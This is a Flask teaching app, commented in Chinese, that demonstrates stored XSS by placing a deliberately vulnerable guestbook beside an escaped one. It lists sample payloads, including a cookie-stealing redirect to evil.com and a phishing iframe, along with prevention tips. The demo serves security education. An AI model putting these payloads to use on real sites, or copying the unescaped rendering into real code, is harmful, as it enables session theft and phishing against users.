"""
XSS (跨站脚本攻击) 演示 - Web 版本
使用 Flask 提供前端页面，直观展示 XSS 攻击原理和防护
"""

from flask import Flask, request, render_template_string, session, redirect, url_for
import html
import secrets

app = Flask(__name__)
app.secret_key = secrets.token_hex(16)

# 模拟的留言存储（实际应该用数据库）
messages_unsafe = []  # 不安全的存储
messages_safe = []    # 安全的存储


def init_sample_data():
    """初始化示例数据"""
    global messages_unsafe, messages_safe
    
    # 正常的留言
    normal_messages = [
        {"user": "张三", "content": "这个网站真不错！"},
        {"user": "李四", "content": "学到了很多东西，谢谢分享"},
        {"user": "王五", "content": "界面设计得很漂亮"},
    ]
    
    messages_unsafe = normal_messages.copy()
    messages_safe = normal_messages.copy()


# HTML 模板
HTML_TEMPLATE = '''
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>XSS 跨站脚本攻击演示</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Microsoft YaHei', Arial, sans-serif;
            background: linear-gradient(135deg, #f093fb 0%, #f5576c 100%);
            min-height: 100vh;
            padding: 20px;
        }
        
        .container {
            max-width: 1400px;
            margin: 0 auto;
        }
        
        h1 {
            text-align: center;
            color: white;
            margin-bottom: 10px;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.3);
        }
        
        .subtitle {
            text-align: center;
            color: rgba(255,255,255,0.9);
            margin-bottom: 30px;
            font-size: 16px;
        }
        
        .warning-banner {
            background: #ff6b6b;
            color: white;
            padding: 15px;
            border-radius: 8px;
            margin-bottom: 20px;
            text-align: center;
            font-weight: bold;
            animation: pulse 2s infinite;
        }
        
        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.8; }
        }
        
        .user-info {
            background: white;
            padding: 15px;
            border-radius: 8px;
            margin-bottom: 20px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            box-shadow: 0 4px 6px rgba(0,0,0,0.1);
        }
        
        .cookie-display {
            background: #f8f9fa;
            padding: 10px;
            border-radius: 4px;
            font-family: monospace;
            font-size: 12px;
            word-break: break-all;
        }
        
        .demo-grid {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
            margin-bottom: 20px;
        }
        
        @media (max-width: 968px) {
            .demo-grid {
                grid-template-columns: 1fr;
            }
        }
        
        .demo-section {
            background: white;
            border-radius: 12px;
            padding: 25px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.2);
        }
        
        .section-header {
            display: flex;
            align-items: center;
            justify-content: space-between;
            margin-bottom: 20px;
            padding-bottom: 15px;
            border-bottom: 3px solid;
        }
        
        .unsafe-section .section-header {
            border-bottom-color: #dc3545;
        }
        
        .safe-section .section-header {
            border-bottom-color: #28a745;
        }
        
        .section-title {
            font-size: 22px;
            font-weight: bold;
        }
        
        .unsafe-section .section-title {
            color: #dc3545;
        }
        
        .safe-section .section-title {
            color: #28a745;
        }
        
        .badge {
            padding: 4px 12px;
            border-radius: 12px;
            font-size: 12px;
            font-weight: bold;
            color: white;
        }
        
        .badge-danger {
            background: #dc3545;
        }
        
        .badge-success {
            background: #28a745;
        }
        
        .form-group {
            margin-bottom: 15px;
        }
        
        label {
            display: block;
            margin-bottom: 5px;
            font-weight: bold;
            color: #555;
        }
        
        input[type="text"],
        textarea {
            width: 100%;
            padding: 10px;
            border: 2px solid #ddd;
            border-radius: 6px;
            font-size: 14px;
            font-family: inherit;
            transition: border-color 0.3s;
        }
        
        input[type="text"]:focus,
        textarea:focus {
            outline: none;
            border-color: #f5576c;
        }
        
        textarea {
            resize: vertical;
            min-height: 80px;
        }
        
        button {
            padding: 10px 20px;
            border: none;
            border-radius: 6px;
            font-size: 14px;
            cursor: pointer;
            transition: all 0.3s;
            font-weight: bold;
        }
        
        .btn-unsafe {
            background: #dc3545;
            color: white;
        }
        
        .btn-unsafe:hover {
            background: #c82333;
        }
        
        .btn-safe {
            background: #28a745;
            color: white;
        }
        
        .btn-safe:hover {
            background: #218838;
        }
        
        .message-list {
            margin-top: 20px;
            max-height: 400px;
            overflow-y: auto;
        }
        
        .message-item {
            background: #f8f9fa;
            padding: 15px;
            margin-bottom: 10px;
            border-radius: 8px;
            border-left: 4px solid #ddd;
        }
        
        .message-user {
            font-weight: bold;
            color: #333;
            margin-bottom: 5px;
        }
        
        .message-content {
            color: #666;
            line-height: 1.6;
        }
        
        .alert-box {
            padding: 15px;
            border-radius: 8px;
            margin-top: 15px;
            font-weight: bold;
        }
        
        .alert-danger {
            background: #f8d7da;
            color: #721c24;
            border: 2px solid #f5c6cb;
        }
        
        .alert-warning {
            background: #fff3cd;
            color: #856404;
            border: 2px solid #ffeaa7;
        }
        
        .alert-success {
            background: #d4edda;
            color: #155724;
            border: 2px solid #c3e6cb;
        }
        
        .attack-examples {
            background: white;
            border-radius: 12px;
            padding: 25px;
            margin-bottom: 20px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.2);
        }
        
        .attack-examples h2 {
            color: #333;
            margin-bottom: 20px;
            padding-bottom: 10px;
            border-bottom: 3px solid #f5576c;
        }
        
        .example-card {
            background: #f8f9fa;
            border: 2px solid #e9ecef;
            border-radius: 8px;
            padding: 15px;
            margin-bottom: 15px;
            cursor: pointer;
            transition: all 0.3s;
        }
        
        .example-card:hover {
            border-color: #f5576c;
            transform: translateX(5px);
        }
        
        .example-title {
            font-weight: bold;
            color: #333;
            margin-bottom: 8px;
        }
        
        .example-code {
            background: #2d2d2d;
            color: #f8f8f2;
            padding: 10px;
            border-radius: 4px;
            font-family: 'Courier New', monospace;
            font-size: 13px;
            margin: 10px 0;
            overflow-x: auto;
        }
        
        .example-desc {
            color: #666;
            font-size: 14px;
            line-height: 1.6;
        }
        
        .prevention-tips {
            background: white;
            border-radius: 12px;
            padding: 25px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.2);
        }
        
        .prevention-tips h2 {
            color: #333;
            margin-bottom: 20px;
            padding-bottom: 10px;
            border-bottom: 3px solid #28a745;
        }
        
        .tip-item {
            background: #e8f5e9;
            border-left: 4px solid #28a745;
            padding: 15px;
            margin-bottom: 15px;
            border-radius: 4px;
        }
        
        .tip-item h3 {
            color: #28a745;
            margin-bottom: 8px;
        }
        
        .tip-item p {
            color: #555;
            line-height: 1.6;
        }
        
        .code-comparison {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 15px;
            margin-top: 10px;
        }
        
        @media (max-width: 768px) {
            .code-comparison {
                grid-template-columns: 1fr;
            }
        }
        
        .code-block {
            padding: 15px;
            border-radius: 6px;
            font-family: 'Courier New', monospace;
            font-size: 13px;
        }
        
        .code-bad {
            background: #f8d7da;
            border: 2px solid #dc3545;
        }
        
        .code-good {
            background: #d4edda;
            border: 2px solid #28a745;
        }
        
        .stolen-cookie-alert {
            position: fixed;
            top: 20px;
            right: 20px;
            background: #dc3545;
            color: white;
            padding: 20px;
            border-radius: 8px;
            box-shadow: 0 4px 12px rgba(0,0,0,0.3);
            z-index: 1000;
            animation: slideIn 0.5s ease-out;
            max-width: 400px;
        }
        
        @keyframes slideIn {
            from {
                transform: translateX(400px);
                opacity: 0;
            }
            to {
                transform: translateX(0);
                opacity: 1;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>🔥 XSS 跨站脚本攻击演示</h1>
        <p class="subtitle">直观体验 XSS 攻击原理及防护方法</p>
        
        <div class="warning-banner">
            ⚠️ 警告：这是一个教学演示系统，展示 XSS 漏洞及其危害。请勿在生产环境使用不安全的方式！
        </div>
        
        <!-- 用户信息 -->
        <div class="user-info">
            <div>
                <strong>当前用户：</strong>{{ current_user }}
                <br><small style="color: #666;">尝试用不同用户名登录，体验 Cookie 窃取</small>
            </div>
            <div style="flex: 1; margin-left: 20px;">
                <strong>你的 Cookie/Session：</strong>
                <div class="cookie-display">{{ session_id }}</div>
            </div>
        </div>
        
        <!-- 对比演示区 -->
        <div class="demo-grid">
            <!-- 不安全的留言板 -->
            <div class="demo-section unsafe-section">
                <div class="section-header">
                    <span class="section-title">❌ 不安全的留言板</span>
                    <span class="badge badge-danger">存在 XSS 漏洞</span>
                </div>
                
                <form method="POST" action="/post/unsafe">
                    <div class="form-group">
                        <label for="unsafe_user">用户名：</label>
                        <input type="text" id="unsafe_user" name="username" 
                               value="{{ current_user }}" required>
                    </div>
                    
                    <div class="form-group">
                        <label for="unsafe_content">留言内容：</label>
                        <textarea id="unsafe_content" name="content" 
                                  placeholder="尝试输入: <script>alert('XSS攻击!')</script>" 
                                  required></textarea>
                    </div>
                    
                    <button type="submit" class="btn-unsafe">发布留言（不安全）</button>
                </form>
                
                {% if alert_message %}
                <div class="alert-box alert-danger">
                    {{ alert_message }}
                </div>
                {% endif %}
                
                <div class="message-list">
                    <h3 style="margin-bottom: 15px; color: #333;">留言列表：</h3>
                    {% for msg in unsafe_messages %}
                    <div class="message-item">
                        <div class="message-user">{{ msg.user }}</div>
                        <div class="message-content">{{ msg.content | safe }}</div>
                    </div>
                    {% endfor %}
                </div>
            </div>
            
            <!-- 安全的留言板 -->
            <div class="demo-section safe-section">
                <div class="section-header">
                    <span class="section-title">✅ 安全的留言板</span>
                    <span class="badge badge-success">已防止 XSS</span>
                </div>
                
                <form method="POST" action="/post/safe">
                    <div class="form-group">
                        <label for="safe_user">用户名：</label>
                        <input type="text" id="safe_user" name="username" 
                               value="{{ current_user }}" required>
                    </div>
                    
                    <div class="form-group">
                        <label for="safe_content">留言内容：</label>
                        <textarea id="safe_content" name="content" 
                                  placeholder="即使输入恶意代码也会被转义" 
                                  required></textarea>
                    </div>
                    
                    <button type="submit" class="btn-safe">发布留言（安全）</button>
                </form>
                
                <div class="alert-box alert-success" style="margin-top: 15px;">
                    ✓ 此留言板对所有输出进行了 HTML 转义，XSS 攻击无效
                </div>
                
                <div class="message-list">
                    <h3 style="margin-bottom: 15px; color: #333;">留言列表：</h3>
                    {% for msg in safe_messages %}
                    <div class="message-item">
                        <div class="message-user">{{ msg.user }}</div>
                        <div class="message-content">{{ msg.content }}</div>
                    </div>
                    {% endfor %}
                </div>
            </div>
        </div>
        
        <!-- XSS 攻击示例 -->
        <div class="attack-examples">
            <h2>💉 常见 XSS 攻击 Payload（点击自动填充到不安全留言板）</h2>
            
            <div class="example-card" onclick="fillUnsafeForm('<script>alert(\'XSS攻击成功！\')</script>')">
                <div class="example-title">1. 弹窗攻击</div>
                <div class="example-code">&lt;script&gt;alert('XSS攻击成功！')&lt;/script&gt;</div>
                <div class="example-desc">
                    最简单的 XSS 测试，会在页面加载时弹出警告框。这说明 JavaScript 代码被执行了。
                </div>
            </div>
            
            <div class="example-card" onclick="fillUnsafeForm('<script>document.location=\'http://evil.com/steal?cookie=\'+document.cookie</script>')">
                <div class="example-title">2. Cookie 窃取攻击</div>
                <div class="example-code">&lt;script&gt;document.location='http://evil.com/steal?cookie='+document.cookie&lt;/script&gt;</div>
                <div class="example-desc">
                    将用户的 Cookie 发送到攻击者的服务器，导致账号被盗。这是最危险的 XSS 攻击之一。
                </div>
            </div>
            
            <div class="example-card" onclick="fillUnsafeForm('<img src=x onerror=alert(\'图片加载失败触发XSS\')>')">
                <div class="example-title">3. 事件处理器注入</div>
                <div class="example-code">&lt;img src=x onerror=alert('图片加载失败触发XSS')&gt;</div>
                <div class="example-desc">
                    利用 HTML 标签的事件处理器（如 onerror、onclick）执行恶意代码，绕过简单的 script 标签过滤。
                </div>
            </div>
            
            <div class="example-card" onclick="fillUnsafeForm('<script>document.body.innerHTML=\'<h1>网页被篡改了！</h1>\'</script>')">
                <div class="example-title">4. 网页内容篡改</div>
                <div class="example-code">&lt;script&gt;document.body.innerHTML='&lt;h1&gt;网页被篡改了！&lt;/h1&gt;'&lt;/script&gt;</div>
                <div class="example-desc">
                    修改网页内容，可以用于钓鱼攻击或传播虚假信息。
                </div>
            </div>
            
            <div class="example-card" onclick="fillUnsafeForm('<iframe src=\'http://phishing-site.com\' width=\'100%\' height=\'500\'></iframe>')">
                <div class="example-title">5. 嵌入钓鱼页面</div>
                <div class="example-code">&lt;iframe src='http://phishing-site.com' width='100%' height='500'&gt;&lt;/iframe&gt;</div>
                <div class="example-desc">
                    在页面中嵌入钓鱼网站，诱骗用户输入敏感信息。
                </div>
            </div>
        </div>
        
        <!-- 防护建议 -->
        <div class="prevention-tips">
            <h2>🛡️ 如何预防 XSS 攻击</h2>
            
            <div class="tip-item">
                <h3>1. HTML 实体编码（最重要！）</h3>
                <p>将所有特殊字符转换为 HTML 实体，使浏览器将其作为文本显示而非执行代码。</p>
                <div class="code-comparison">
                    <div class="code-block code-bad">
<strong>❌ 不安全：</strong><br>
{{ '{{' }} content {{ '}}' }}<br><br>
直接输出用户输入的内容
                    </div>
                    <div class="code-block code-good">
<strong>✅ 安全：</strong><br>
{{ '{{' }} content | escape {{ '}}' }}<br>
或<br>
html.escape(content)<br><br>
对内容进行 HTML 转义
                    </div>
                </div>
            </div>
            
            <div class="tip-item">
                <h3>2. 设置 HttpOnly Cookie</h3>
                <p>
                    给 Cookie 添加 HttpOnly 标志，JavaScript 无法访问这些 Cookie，防止被窃取。<br>
                    <code>Set-Cookie: session=xxx; HttpOnly; Secure</code>
                </p>
            </div>
            
            <div class="tip-item">
                <h3>3. 内容安全策略 (CSP)</h3>
                <p>
                    通过 HTTP 头限制页面可以加载的资源来源。<br>
                    <code>Content-Security-Policy: default-src 'self'</code>
                </p>
            </div>
            
            <div class="tip-item">
                <h3>4. 输入验证和过滤</h3>
                <ul style="margin-left: 20px; margin-top: 10px;">
                    <li>对用户输入进行严格验证</li>
                    <li>过滤或转义特殊字符（&lt; &gt; " ' & 等）</li>
                    <li>使用白名单机制，只允许安全的标签和属性</li>
                </ul>
            </div>
            
            <div class="tip-item">
                <h3>5. 使用现代框架</h3>
                <p>
                    React、Vue、Angular 等现代前端框架默认会对输出进行转义，降低 XSS 风险。
                </p>
            </div>
        </div>
    </div>
    
    <script>
        function fillUnsafeForm(content) {
            document.getElementById('unsafe_content').value = content;
            
            // 滚动到表单
            document.querySelector('.unsafe-section').scrollIntoView({ 
                behavior: 'smooth' 
            });
            
            // 高亮显示
            const textarea = document.getElementById('unsafe_content');
            textarea.style.background = '#fff3cd';
            textarea.style.borderColor = '#ffc107';
            setTimeout(() => {
                textarea.style.background = '';
                textarea.style.borderColor = '';
            }, 1500);
        }
        
        // 检测是否有 Cookie 被窃取的提示
        {% if stolen_cookie_alert %}
        const alertDiv = document.createElement('div');
        alertDiv.className = 'stolen-cookie-alert';
        alertDiv.innerHTML = `
            <h3 style="margin-bottom: 10px;">🚨 Cookie 被窃取！</h3>
            <p>{{ stolen_cookie_alert }}</p>
            <p style="margin-top: 10px; font-size: 12px;">这就是 XSS 攻击的危害！</p>
        `;
        document.body.appendChild(alertDiv);
        
        setTimeout(() => {
            alertDiv.remove();
        }, 5000);
        {% endif %}
    </script>
</body>
</html>
'''


@app.route('/')
def index():
    """首页"""
    if 'username' not in session:
        session['username'] = '访客用户'
    
    return render_template_string(HTML_TEMPLATE,
                                  current_user=session['username'],
                                  session_id=request.cookies.get('session_id', '无'),
                                  unsafe_messages=messages_unsafe,
                                  safe_messages=messages_safe,
                                  alert_message=None,
                                  stolen_cookie_alert=None)


@app.route('/set_user/<username>')
def set_user(username):
    """设置当前用户"""
    session['username'] = username
    
    # 设置一个模拟的 session cookie
    session_id = f"session_{username}_{secrets.token_hex(8)}"
    resp = redirect(url_for('index'))
    resp.set_cookie('session_id', session_id)
    
    return resp


@app.route('/post/unsafe', methods=['POST'])
def post_unsafe():
    """不安全的留言发布 - 存在 XSS 漏洞"""
    username = request.form.get('username', '')
    content = request.form.get('content', '')
    
    # ❌ 危险！直接存储用户输入，不做任何处理
    messages_unsafe.insert(0, {
        "user": username,
        "content": content  # 直接使用 | safe 渲染时会执行 JS
    })
    
    # 检测是否是 XSS 攻击
    alert_msg = None
    stolen_cookie = None
    
    if '<script>' in content.lower() or 'onerror=' in content.lower():
        alert_msg = '⚠️ 检测到恶意脚本！在实际场景中，这段代码会在其他用户浏览时执行！'
        
        # 模拟 Cookie 窃取
        if 'cookie' in content.lower() or 'document.' in content.lower():
            stolen_cookie = f'攻击者已获取你的 Session ID: {request.cookies.get("session_id", "N/A")}'
    
    resp = redirect(url_for('index'))
    resp.set_cookie('session_id', request.cookies.get('session_id', ''))
    
    return render_template_string(HTML_TEMPLATE,
                                  current_user=username,
                                  session_id=request.cookies.get('session_id', '无'),
                                  unsafe_messages=messages_unsafe,
                                  safe_messages=messages_safe,
                                  alert_message=alert_msg,
                                  stolen_cookie_alert=stolen_cookie), 200, {'Set-Cookie': f'session_id={request.cookies.get("session_id", "")}'}


@app.route('/post/safe', methods=['POST'])
def post_safe():
    """安全的留言发布 - 使用 HTML 转义"""
    username = request.form.get('username', '')
    content = request.form.get('content', '')
    
    # ✅ 安全！对内容进行 HTML 转义
    safe_content = html.escape(content)
    
    messages_safe.insert(0, {
        "user": html.escape(username),
        "content": safe_content
    })
    
    resp = redirect(url_for('index'))
    resp.set_cookie('session_id', request.cookies.get('session_id', ''))
    
    return resp


if __name__ == '__main__':
    print("\n" + "="*60)
    print("XSS 跨站脚本攻击演示系统")
    print("="*60)
    print("\n正在初始化...")
    init_sample_data()
    print("✓ 示例数据加载完成\n")
    print("访问地址: http://127.0.0.1:5001")
    print("\n使用说明:")
    print("1. 先访问 /set_user/张三 设置不同用户")
    print("2. 在不安全留言板尝试 XSS 攻击")
    print("3. 在安全留言板测试同样的攻击（会被阻止）")
    print("4. 点击下方的攻击示例自动填充\n")
    print("="*60 + "\n")
    
    app.run(debug=True, host='127.0.0.1', port=5001)
